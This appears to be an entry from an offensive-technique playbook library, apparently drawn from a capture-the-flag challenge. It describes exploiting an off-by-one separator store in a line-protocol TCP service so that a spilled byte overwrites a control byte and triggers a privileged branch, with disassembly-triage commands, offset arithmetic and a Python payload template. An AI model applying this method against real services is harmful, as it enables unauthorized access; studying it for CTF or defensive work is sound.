---
id: separator-store-off-by-one-route-byte-spill
name: separator-store-off-by-one-route-byte-spill
status: library
category: pwn
phase: initial-access
tags: [pwn, off-by-one, bounds-check, line-protocol, pie, in-struct-serializer, control-byte]
conditions_tested:
  - "Stripped PIE ELF64 line-protocol TCP service (x86-64 Linux, container); serializer builds a message in the same struct that holds a route/mode byte at a fixed offset; 16-bit store of a 2-byte separator guarded by an `end+1 <= LIMIT` check."
limitations:
  - "Only one target seen. The single spilled byte value was the ASCII space (0x20) from a \": \" separator; other separators/values would need the branch test to accept them."
  - "Depends on the control byte sitting immediately after the guarded region and on branch logic that tests individual bits (here a bit test, not an equality test)."
  - "Not tried against protocols where field lengths are not attacker-controlled up to a max, so prefix engineering may be impossible."
targets_validated_on: 1
last_verified: 2026-12-03
mitre_attack: [T1190, T1203]
---

## Trigger

A text/line protocol service (OPEN / SUBJECT / HEADER / SEND style commands)
builds an output record inside a fixed-size region of a struct, and a control
or route byte lives directly after that region. In the disassembly the
serializer stores a 2-byte separator (for example `": "`, `movw $0x203a`) in
one instruction after a bounds check that reads `lea 1(%reg); cmp $LIMIT; ja
fail`, i.e. it validates `end + 1 <= LIMIT` but writes `end` and `end + 1`
(two bytes) so the second byte lands at offset `LIMIT`. A later command
branches on a bit of the byte at `LIMIT`.

### Fast applicability check

```bash
objdump -d -M att --no-show-raw-insn $BIN | grep -nE 'movw +\$0x[0-9a-f]{4},|mov +%[a-z0-9]+w,\(' | head -40
objdump -d -M att --no-show-raw-insn $BIN | grep -nE 'cmp +\$0x[0-9a-f]+,%r.x' | head -40   # find the `LIMIT` immediate near the store
```

**Positive signal:** a 16-bit store whose preceding compare is against
`end+1` (or `end` with `ja`/`jae` off by one) and `LIMIT` equals the offset of
another field the program later tests (`test $imm, byte [struct+LIMIT]`).
**Negative signal:** the check includes the full store width (`end+2`), or the
byte after the region is padding that nothing reads.

## Prerequisites

| Requirement | Detail |
|---|---|
| Access level | Anonymous TCP client to the service |
| Network position | Reachable service port (per-session instances may change port; use the one printed by the launcher) |
| Tools required | objdump/Ghidra, gdb (for tracing offsets), Python 3 sockets or pwntools |
| Credentials | None |

## Procedure

### Step 1: Locate the guarded store and the control byte

Disassemble the serializer. Record `LIMIT` from the compare, the struct base
(destination register), and which later handler reads `byte [base+LIMIT]`
and what bit/value it tests.

```bash
objdump -d -M att --no-show-raw-insn $BIN > $EVID/disasm.txt
grep -nE 'test +\$0x[0-9a-f]+,0x'"$(printf '%x' $LIMIT)"'\(' $EVID/disasm.txt
```

Decide which separator byte value you can spill (second byte of the store)
and confirm the control-byte test accepts it (e.g. `0x20` satisfies `test $0x20`).

### Step 2: Derive the offset equation

Write the serialized length before the first variable item as a function of
the attacker-controlled fields. Confirm with gdb by breaking at the store and
logging `name_len`, `start_off`, `end+1` per iteration.

```text
prefix = FIXED + len(f1) + len(f2) + ... + digits(len(body))
# only the length digits of body are serialized, not its content
```

### Step 3: Engineer the prefix and a second short item

Max out the bounded fields so `prefix` is as large as the protocol allows,
then add items so that some item's name ends at `LIMIT - 1`
(its `end + 1 == LIMIT` passes the check, and the separator's second byte
lands on `LIMIT`). A required marker item (the one the privileged path looks
for) goes first; a short filler item goes second so the arithmetic closes.

```python
def item_end(start, name_len): return start + name_len        # offset of ':'
# solve: start_of_item2 + len(name2) == LIMIT - 1 + 0  -> end+1 == LIMIT
```

Use binary search over filler length if the arithmetic is off by a constant.

### Step 4: Send, seal and trigger the branch

```python
lines = [f"OPEN {'A'*$MAX_F1}", "ROUTE $NORMAL_ROUTE", f"RECIPIENT {'B'*$MAX_F2}",
         f"SUBJECT {'C'*$MAX_F3}", f"BODY {'D'*$BODYLEN}",
         "HEADER $MARKER_NAME", f"HEADER {'E'*$FILLER_LEN}", "SEND", "DISPATCH", "QUIT"]
s.sendall(("\r\n".join(lines)+"\r\n").encode())
```

**Expected output pattern:**
```
250 <privileged-path banner>
250 <secret/flag line>
```

## Expected success signal

The privileged branch message (one that never appears with a normal route
byte) is returned, and the sealed record length equals the predicted length
(`LIMIT + 1`).

## Verification

Run the same command sequence with the filler item one byte shorter or
longer: the privileged branch must disappear, proving the spill (and not the
marker item alone) selects it. gdb: watch `byte [base+LIMIT]` change to the
separator's second byte at the filler's store.

**Confirmed when:** only the exact-length filler yields the privileged response
and the watch shows the control byte rewritten.

## Alternative approaches

| Tool | Command | Notes |
|---|---|---|
| gdb breakpoint trace | `break *$STORE_ADDR` + `commands` printing `rsi`, name_len | Quick way to validate offset arithmetic |
| Fuzz item lengths | loop filler 1..N, grep for privileged banner | Works without disassembly if responses differ |
| Overlong single item | one item whose name ends exactly at `LIMIT-1` | Use if the marker item is not required to be first |

## Known false positives

- A guard written as `end + 2 <= LIMIT` looks similar but is safe.
- Spilling a byte that the branch never reads (padding) gives no behavioural change.
- The first item's separator ending near `LIMIT` is not enough: the check must be exactly at the boundary (`end+1 == LIMIT`).
- Counting body content bytes instead of just the length digits shifts the offset.

## Failures

- A stale or wrong instance port gives timeouts, not protocol errors; use the port printed by the instance launcher for the current session.
- Off-by-N prefix arithmetic yields a normal response; fix with a gdb trace of per-item offsets rather than guessing.

## Stop conditions

Park after two payloads whose traced offsets prove `end+1 == LIMIT` yet the
privileged branch does not fire: the branch test or control byte was
misidentified; re-read the handler before sending more.
